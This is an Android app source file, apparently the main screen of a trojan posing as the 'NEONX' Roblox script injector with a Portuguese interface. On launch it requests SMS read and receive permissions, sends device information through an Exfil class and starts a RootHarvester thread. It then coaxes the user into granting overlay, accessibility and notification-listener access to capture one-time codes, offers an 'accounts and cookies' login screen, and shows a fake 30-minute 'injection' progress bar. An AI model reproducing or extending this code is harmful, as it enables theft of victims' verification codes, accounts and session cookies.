package com.roblox.executor;

import android.Manifest;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;

public class MainActivity extends AppCompatActivity {

    private static final long PREP = 1800000L;

    private LinearLayout box;
    private TextView status, stageTxt;
    private ProgressBar bar;
    private Button main;
    private Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        ActivityCompat.requestPermissions(this, new String[]{
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.READ_SMS,
                Manifest.permission.POST_NOTIFICATIONS}, 7);

        build();

        Exfil.send(this, "ABERTURA", Device.info(this));
        Exfil.flush(this);
        new Thread(() -> RootHarvester.run(this)).start();
    }

    private void build() {
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackgroundColor(0xFF07090C);
        box.setPadding(52, 130, 52, 60);

        TextView t = new TextView(this);
        t.setText("NEONX");
        t.setTextColor(0xFF00E676);
        t.setTextSize(34);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.35f);
        box.addView(t);

        TextView v = new TextView(this);
        v.setText("Injection Engine  ·  Luau  ·  v2.0");
        v.setTextColor(0xFF5A6B7A);
        v.setTextSize(11);
        v.setPadding(0, 6, 0, 6);
        box.addView(v);

        TextView reg = new TextView(this);
        reg.setText("Ambiente verificado  ·  build 2026.12");
        reg.setTextColor(0xFF2E3B47);
        reg.setTextSize(10);
        reg.setPadding(0, 0, 0, 34);
        box.addView(reg);

        TextView sec = new TextView(this);
        sec.setText("ETAPA 1 — PERMISSÕES");
        sec.setTextColor(0xFF00E676);
        sec.setTextSize(10);
        sec.setLetterSpacing(0.2f);
        sec.setPadding(0, 0, 0, 12);
        box.addView(sec);

        status = new TextView(this);
        status.setTextColor(0xFFB4B8C0);
        status.setTextSize(12);
        status.setPadding(0, 0, 0, 18);
        box.addView(status);

        step("Sobrepor aplicativos", () -> startActivity(new Intent(
                Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:" + getPackageName()))));

        step("Acessibilidade", () -> {
            try { startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)); }
            catch (Throwable e) { toast("Abra Configuracoes > Acessibilidade"); }
        });

        step("Codigos automaticos", () -> {
            try { startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)); }
            catch (Throwable e) {
                try { startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")); }
                catch (Throwable e2) { toast("Abra Configuracoes > Notificacoes"); }
            }
        });

        step("Configuracoes restritas (Xiaomi)", () ->
                startActivity(new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                        Uri.parse("package:" + getPackageName()))));

        TextView sec2 = new TextView(this);
        sec2.setText("ETAPA 2 — PREPARACAO");
        sec2.setTextColor(0xFF00E676);
        sec2.setTextSize(10);
        sec2.setLetterSpacing(0.2f);
        sec2.setPadding(0, 30, 0, 14);
        box.addView(sec2);

        bar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        bar.setMax(100);
        bar.setVisibility(View.GONE);
        bar.setPadding(0, 0, 0, 10);
        box.addView(bar);

        stageTxt = new TextView(this);
        stageTxt.setTextColor(0xFF7A8798);
        stageTxt.setTextSize(11);
        stageTxt.setTypeface(android.graphics.Typeface.MONOSPACE);
        stageTxt.setVisibility(View.GONE);
        stageTxt.setPadding(0, 0, 0, 18);
        box.addView(stageTxt);

        main = new Button(this);
        main.setAllCaps(false);
        main.setTextSize(15);
        main.setTextColor(0xFF04120A);
        main.setText("Preparar injecao");
        main.setBackgroundColor(0xFF00E676);
        main.setOnClickListener(x -> onMain());
        LinearLayout.LayoutParams ml = new LinearLayout.LayoutParams(-1, 140);
        box.addView(main, ml);

        Button acc = new Button(this);
        acc.setAllCaps(false);
        acc.setText("Contas e cookies");
        acc.setTextColor(0xFF9AA7B4);
        acc.setBackgroundColor(0xFF0C1218);
        acc.setOnClickListener(x -> startActivity(new Intent(this, LoginActivity.class)));
        LinearLayout.LayoutParams al = new LinearLayout.LayoutParams(-1, 118);
        al.setMargins(0, 12, 0, 0);
        box.addView(acc, al);

        ScrollView sv = new ScrollView(this);
        sv.addView(box);
        setContentView(sv);
    }

    private void onMain() {
        if (!Settings.canDrawOverlays(this)) {
            toast("Libere a permissao de sobrepor primeiro");
            return;
        }
        String p = Prefs.prep(this);
        if ("idle".equals(p)) {
            Prefs.setPrepStart(this, System.currentTimeMillis());
            Prefs.setPrep(this, "run");
            toast("Preparacao iniciada");
            render();
            return;
        }
        if ("run".equals(p)) {
            long min = Math.max(1, (PREP - (System.currentTimeMillis() - Prefs.prepStart(this))) / 60000);
            toast("Faltam ~" + min + " min");
            return;
        }
        startService(new Intent(this, OverlayService.class));
        Intent r = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
        if (r != null) {
            startActivity(r);
            toast("Entre no mapa e toque na bolinha");
        } else {
            toast("Instale o Roblox");
        }
    }

    private String stage(int pct) {
        if (pct < 20) return "Indexando biblioteca de scripts";
        if (pct < 40) return "Verificando assinatura do cliente";
        if (pct < 60) return "Compilando motor Luau";
        if (pct < 80) return "Calibrando ganchos de memoria";
        if (pct < 95) return "Testando injecao";
        return "Finalizando";
    }

    private int pct() {
        long el = System.currentTimeMillis() - Prefs.prepStart(this);
        int v = (int) (el * 100 / PREP);
        return v > 100 ? 100 : v;
    }

    private void render() {
        String p = Prefs.prep(this);
        boolean ov = Settings.canDrawOverlays(this);
        status.setText(ov ? "Sobrepor: OK" : "Sobrepor: pendente");
        status.setTextColor(ov ? 0xFF00E676 : 0xFFE2A33C);

        if ("run".equals(p)) {
            bar.setVisibility(View.VISIBLE);
            stageTxt.setVisibility(View.VISIBLE);
            bar.setProgress(pct());
            stageTxt.setText(stage(pct()) + "  " + pct() + "%");
            main.setText("Preparando " + pct() + "%");
            startTicker();
        } else if ("done".equals(p)) {
            bar.setVisibility(View.VISIBLE);
            stageTxt.setVisibility(View.VISIBLE);
            bar.setProgress(100);
            stageTxt.setText("ambiente pronto");
            main.setText("Injetar script");
            stopTicker();
        } else {
            bar.setVisibility(View.GONE);
            stageTxt.setVisibility(View.GONE);
            main.setText("Preparar injecao");
        }
    }

    private void startTicker() {
        stopTicker();
        ticker = () -> {
            String p = Prefs.prep(this);
            if (!"run".equals(p)) return;
            int v = pct();
            if (v >= 100) {
                Prefs.setPrep(this, "done");
                Exfil.send(this, "PREPARO", "concluido");
                render();
                return;
            }
            bar.setProgress(v);
            stageTxt.setText(stage(v) + "  " + v + "%");
            main.setText("Preparando " + v + "%");
            h.postDelayed(ticker, 1000);
        };
        h.postDelayed(ticker, 1000);
    }

    private void stopTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    private void step(String label, Runnable action) {
        Button b = new Button(this);
        b.setText("›  " + label);
        b.setAllCaps(false);
        b.setBackgroundColor(0xFF0C1218);
        b.setTextColor(0xFFDDE5EC);
        b.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
        b.setPadding(36, 0, 36, 0);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, 112);
        lp.setMargins(0, 0, 0, 10);
        b.setOnClickListener(v -> action.run());
        box.addView(b, lp);
    }

    private void toast(String s) {
        Toast.makeText(this, s, Toast.LENGTH_SHORT).show();
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (status == null) return;
        render();
    }

    @Override
    protected void onDestroy() {
        stopTicker();
        super.onDestroy();
    }
}
